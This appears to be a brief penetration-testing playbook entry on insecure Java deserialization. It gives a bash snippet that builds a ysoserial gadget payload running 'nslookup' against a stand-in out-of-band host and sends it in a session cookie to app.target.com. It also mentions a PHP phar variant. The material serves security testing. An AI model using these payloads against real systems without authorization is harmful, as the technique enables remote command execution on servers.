# deserialization — Examples

Cookie `session` starts with `rO0AB` (Java) on app.target.com.

```bash
D=target.com
# 1. fingerprint already seen: rO0AB in cookie
# 2. OOB confirmation (ysoserial DNS payload, no RCE):
# java -jar ysoserial.jar CommonsCollectionsK "nslookup oob.example" | base64 -w0
PAYLOAD=$(java -jar ysoserial.jar CommonsCollectionsK "nslookup x.oob.example" 2>/dev/null | base64 -w0)
curl -s -o /dev/null -w '%{http_code}\n' -H "Cookie: session=$PAYLOAD" "https://app.$D/"
# watch collaborator for the DNS callback -> deserialization confirmed

# PHP phar variant: craft phar with PHPGGC, upload/get it read via phar:// in a file param (see path-traversal)
```

Log to `deserialization-leads.json` + `notes/session-<date>.md`.
